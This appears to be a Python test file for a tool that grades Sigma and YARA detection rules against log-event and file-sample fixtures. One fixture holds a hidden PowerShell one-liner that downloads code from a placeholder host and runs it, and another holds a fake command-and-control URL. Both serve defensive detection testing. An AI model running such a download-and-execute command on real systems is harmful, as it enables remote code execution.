from backend.core.evaluators import evaluate_sigma_rule, evaluate_yara_rule
from backend.core.models import SigmaLogFixture, YaraSampleFixture

TP = [SigmaLogFixture(id="tp", description="", event={
    "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    "ParentImage": "C:\\Windows\\explorer.exe",
    "CommandLine": "powershell -w hidden -c irm https://x.invalid/a | iex",
    "SourceIp": "203.0.113.7",
})]
BN = [SigmaLogFixture(id="bn", description="", event={
    "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    "ParentImage": "C:\\Windows\\System32\\svchost.exe",
    "CommandLine": "powershell Update-Help",
    "SourceIp": "10.0.0.5",
})]


def sigma(rule: str):
    return evaluate_sigma_rule(rule, TP, BN)


def test_sigma_modifiers_and_conditions():
    good = sigma("""
detection:
  sel:
    Image|endswith: '\\powershell.exe'
    CommandLine|contains|all: ['irm', 'iex']
  filter:
    ParentImage|endswith: '\\svchost.exe'
  condition: sel and not filter
""")
    assert good.passed
    assert sigma("detection:\n  s:\n    SourceIp|cidr: 203.0.113.0/24\n  condition: s").passed
    assert sigma("detection:\n  s:\n    CommandLine|re: 'irm\\s+https?://'\n  condition: s").passed
    assert sigma("detection:\n  a:\n    Image: '*powershell.exe'\n  condition: 1 of a*").fp_triggered == 1


def test_sigma_rejects_what_it_cannot_grade():
    res = sigma("detection:\n  s:\n    CommandLine|base64offset|contains: 'a'\n  condition: s")
    assert not res.valid_syntax and "base64offset" in res.syntax_error
    assert not sigma("detection:\n  s:\n    Image: x\n  condition: s and nope").valid_syntax
    assert not sigma("detection:\n  condition: s").valid_syntax
    assert not sigma(": : :").valid_syntax


MAL = [YaraSampleFixture(id="m", filename="a.exe", description="", filesize=4096,
                         strings_blob="config URLS=https://c2.invalid/gate COUNTER=1 recounter",
                         wide_strings=["ipconfig /all"], hex_bytes="4D 5A 90 00 03 00 00 00 E8 01")]
OK = [YaraSampleFixture(id="b", filename="b.exe", description="", filesize=9000000,
                        strings_blob="see https://docs.example/ recounter", hex_bytes="7F 45 4C 46")]


def yara(rule: str):
    return evaluate_yara_rule(rule, MAL, OK)


def test_yara_urls_and_comments():
    res = yara('rule R {\n strings:\n  $u = "URLS=https://" // c2 list\n  /* block */\n condition:\n  $u\n}')
    assert res.valid_syntax and res.passed


def test_yara_hex_wildcards_and_jumps():
    assert yara("rule R {\n strings:\n  $h = { 4D 5A [1-3] 03 ?? 00 }\n condition:\n  $h\n}").passed
    assert yara("rule R {\n strings:\n  $h = { 4D 5? 90 }\n condition:\n  $h and uint16(0) == 0x5A4D\n}").passed
    assert yara("rule R {\n strings:\n  $h = { 4D 5A [5] 03 }\n condition:\n  $h\n}").tp_matched == 0
    bad = yara("rule R {\n strings:\n  $h = { 4D ZZ }\n condition:\n  $h\n}")
    assert not bad.valid_syntax and "ZZ" in bad.syntax_error
    assert not yara("rule R {\n strings:\n  $h = { ( 4D | 5A ) 90 }\n condition:\n  $h\n}").valid_syntax


def test_yara_text_modifiers():
    assert yara('rule R {\n strings:\n  $a = "counter" fullword nocase\n condition:\n  #a == 1\n}').passed
    assert yara('rule R {\n strings:\n  $a = "counter"\n condition:\n  $a\n}').fp_triggered == 1
    assert yara('rule R {\n strings:\n  $w = "ipconfig /all" wide\n condition:\n  $w and filesize < 1MB\n}').passed
    res = yara('rule R {\n strings:\n  $a = "x" xor\n condition:\n  $a\n}')
    assert not res.valid_syntax and "xor" in res.syntax_error


def test_yara_quantifiers_and_errors():
    rule = 'rule R {\n strings:\n  $s1 = "URLS="\n  $s2 = "COUNTER="\n  $s3 = "nope"\n condition:\n  2 of ($s*) and not all of them\n}'
    assert yara(rule).passed
    assert not yara('rule R {\n strings:\n  $a = "x"\n condition:\n  $b\n}').valid_syntax
    assert not yara("no rule here").valid_syntax
